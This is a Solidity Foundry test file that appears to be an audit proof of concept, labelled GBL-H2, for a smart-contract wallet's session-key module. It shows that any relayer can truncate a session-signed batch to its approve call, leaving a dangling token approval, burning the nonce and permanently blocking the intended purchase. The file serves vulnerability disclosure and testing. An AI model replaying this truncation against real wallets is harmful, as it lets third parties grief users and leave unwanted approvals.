// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.27;

import { Test } from "forge-std/Test.sol";

import { Factory } from "src/Factory.sol";
import { Stage1Module } from "src/Stage1Module.sol";
import { SessionManager } from "src/extensions/sessions/SessionManager.sol";
import { ParameterOperation, ParameterRule, Permission } from "src/extensions/sessions/explicit/Permission.sol";
import { Nonce } from "src/modules/Nonce.sol";
import { Payload } from "src/modules/Payload.sol";

import { ScsiLib } from "./invariants/ScsiBase.sol";
import { SessLib } from "./invariants/SessionInvariants.t.sol";

interface IWallet2 {

  function execute(bytes calldata, bytes calldata) external payable;
  function readNonce(
    uint256
  ) external view returns (uint256);

}

contract H2Token {

  mapping(address => uint256) public balanceOf;
  mapping(address => mapping(address => uint256)) public allowance;

  function mint(address to, uint256 amt) external {
    balanceOf[to] += amt;
  }

  function approve(address spender, uint256 amt) external returns (bool) {
    allowance[msg.sender][spender] = amt;
    return true;
  }

  function transferFrom(address from, address to, uint256 amt) external returns (bool) {
    require(allowance[from][msg.sender] >= amt, "allowance");
    require(balanceOf[from] >= amt, "balance");
    allowance[from][msg.sender] -= amt;
    balanceOf[from] -= amt;
    balanceOf[to] += amt;
    return true;
  }

}

/// Dapp: buy() pulls PRICE tokens from the caller and records the purchase.
contract H2Shop {

  H2Token public immutable token;
  uint256 public constant PRICE = 100e18;
  mapping(address => uint256) public purchases;

  constructor(
    H2Token t
  ) {
    token = t;
  }

  function buy() external {
    require(token.transferFrom(msg.sender, address(this), PRICE), "pull");
    purchases[msg.sender]++;
  }

}

/// GBL-H2: a session-signed batch can be truncated to a prefix by anyone (relayer / mempool).
contract GBLH2Test is Test {

  Factory factory;
  Stage1Module module;
  SessionManager sm;
  H2Token token;
  H2Shop shop;

  uint256 sessionPk = 0x5E55;
  address sessionKey;
  address owner = address(0xA0);
  address identity = address(0x1D);
  address blacklisted = address(0xB1AC);
  address wallet;

  bytes sessionCfg;
  bytes32 sessionRoot;
  uint256 constant SPACE = 7;

  function setUp() public {
    factory = new Factory();
    module = new Stage1Module(address(factory), address(0));
    sm = new SessionManager();
    token = new H2Token();
    shop = new H2Shop(token);
    sessionKey = vm.addr(sessionPk);

    // Explicit session: perm0 = token.approve (selector-pinned, non-cumulative), perm1 = shop.buy (selector-pinned)
    Permission[] memory perms = new Permission[](2);
    perms[0].target = address(token);
    perms[0].rules = new ParameterRule[](1);
    perms[0].rules[0] = ParameterRule({
      cumulative: false,
      operation: ParameterOperation.EQUAL,
      value: bytes32(H2Token.approve.selector),
      offset: 0,
      mask: bytes32(bytes4(0xffffffff))
    });
    perms[1].target = address(shop);
    perms[1].rules = new ParameterRule[](1);
    perms[1].rules[0] = ParameterRule({
      cumulative: false,
      operation: ParameterOperation.EQUAL,
      value: bytes32(H2Shop.buy.selector),
      offset: 0,
      mask: bytes32(bytes4(0xffffffff))
    });

    bytes memory permBody =
      SessLib.encodeSessionPerms(sessionKey, 0, 0, uint64(block.timestamp + 10 days), perms);
    bytes32 l1 = keccak256(abi.encodePacked(uint8(0), permBody));
    bytes32 l2 = keccak256(abi.encodePacked(uint8(3), blacklisted));
    bytes32 l3 = keccak256(abi.encodePacked(uint8(4), identity));
    sessionRoot = keccak256(abi.encodePacked(keccak256(abi.encodePacked(l1, l2)), l3));
    sessionCfg = abi.encodePacked(uint8(0x00), permBody, uint8(0x31), blacklisted, uint8(0x40), identity);

    // Wallet config: owner (w=1) + SessionManager sapient leaf (w=1), threshold 1 -> session leaf alone meets it
    wallet = factory.deploy(address(module), ScsiLib.imageHash(_leaves(), 1, 0, address(0)));
    token.mint(wallet, 1000e18);
  }

  function _leaves() internal view returns (ScsiLib.Leaf[] memory l) {
    l = new ScsiLib.Leaf[](2);
    l[0] = ScsiLib.Leaf(ScsiLib.LEAF_ECDSA, owner, 1, bytes32(0));
    l[1] = ScsiLib.Leaf(ScsiLib.LEAF_SAPIENT, address(sm), 1, sessionRoot);
  }

  function _walletSig(
    bytes memory sessionSig
  ) internal view returns (bytes memory) {
    bytes[] memory parts = new bytes[](2);
    parts[1] = sessionSig;
    return ScsiLib.encodeSig(_leaves(), parts, 1, 0);
  }

  function _fullBatch() internal view returns (Payload.Call[] memory calls) {
    calls = new Payload.Call[](2);
    calls[0] = ScsiLib.call_(address(token), 0, abi.encodeCall(H2Token.approve, (address(shop), H2Shop(shop).PRICE())));
    calls[1] = ScsiLib.call_(address(shop), 0, abi.encodeCall(H2Shop.buy, ()));
  }

  /// The session key signs the full 2-call batch: returns the per-call signatures (flag + compact sig).
  function _signedCallSigs(
    Payload.Call[] memory calls
  ) internal view returns (bytes[] memory sigs) {
    Payload.Decoded memory d = ScsiLib.decoded(SPACE, 0, calls);
    sigs = new bytes[](calls.length);
    for (uint256 i = 0; i < calls.length; i++) {
      sigs[i] = abi.encodePacked(uint8(i), ScsiLib.signCompact(sessionPk, SessLib.callHash(d, i)));
    }
  }

  function _sessionSig(bytes[] memory callSigs, uint256 count) internal view returns (bytes memory out) {
    out = abi.encodePacked(uint24(sessionCfg.length), sessionCfg, uint8(0));
    for (uint256 i = 0; i < count; i++) {
      out = abi.encodePacked(out, callSigs[i]);
    }
  }

  function test_control_fullBatchExecutes() public {
    Payload.Call[] memory calls = _fullBatch();
    bytes[] memory callSigs = _signedCallSigs(calls);
    vm.prank(address(0xBEEF));
    IWallet2(wallet).execute(ScsiLib.pack(SPACE, 0, calls), _walletSig(_sessionSig(callSigs, 2)));

    assertEq(shop.purchases(wallet), 1, "purchase happened");
    assertEq(token.balanceOf(address(shop)), 100e18, "tokens pulled");
    assertEq(token.allowance(wallet, address(shop)), 0, "allowance consumed");
    assertEq(IWallet2(wallet).readNonce(SPACE), 1, "nonce advanced");
  }

  function test_attack_relayerTruncatesSessionBatch() public {
    // User's session key signs the full batch [approve, buy] and hands it to a relayer.
    Payload.Call[] memory full = _fullBatch();
    bytes[] memory callSigs = _signedCallSigs(full);
    bytes memory fullPayload = ScsiLib.pack(SPACE, 0, full);
    bytes memory fullSig = _walletSig(_sessionSig(callSigs, 2));

    // Relayer builds the prefix payload [approve] with only call signature 0 (same space / nonce).
    Payload.Call[] memory prefix = new Payload.Call[](1);
    prefix[0] = full[0];
    bytes memory prefixPayload = ScsiLib.pack(SPACE, 0, prefix);
    bytes memory prefixSig = _walletSig(_sessionSig(callSigs, 1));

    vm.prank(address(0xBAD)); // any third party
    IWallet2(wallet).execute(prefixPayload, prefixSig);

    // Impact: dangling approval, no purchase, nonce burned
    assertEq(token.allowance(wallet, address(shop)), 100e18, "approval exists");
    assertEq(shop.purchases(wallet), 0, "no purchase");
    assertEq(token.balanceOf(wallet), 1000e18, "no tokens moved");
    assertEq(IWallet2(wallet).readNonce(SPACE), 1, "nonce consumed by truncated batch");

    // The user's original full batch can never run now.
    vm.expectRevert(abi.encodeWithSelector(Nonce.BadNonce.selector, SPACE, 0, 1));
    IWallet2(wallet).execute(fullPayload, fullSig);
    assertEq(shop.purchases(wallet), 0, "full batch never executed");
  }

}
